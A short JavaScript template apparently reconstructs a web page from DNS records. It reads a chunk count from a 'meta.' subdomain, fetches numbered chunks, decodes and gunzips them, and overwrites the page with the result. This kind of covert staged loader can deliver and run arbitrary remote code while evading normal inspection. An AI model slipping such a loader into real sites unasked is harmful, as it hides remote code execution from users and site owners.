(async () => {
  const d = "{{DOMAIN}}";
  const n = Number(((await resolve(`meta.${d}`)).match(/count=(\d+)/) || [])[1]);
  const b64 = (await Promise.all([...Array(n).keys()].map(i => resolve(`c${i}.${d}`)))).join("");
  const bytes = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
  const html = await new Response(new Blob([bytes]).stream().pipeThrough(new DecompressionStream("gzip"))).text();
  document.open();
  document.write(html);
  document.close();
})();
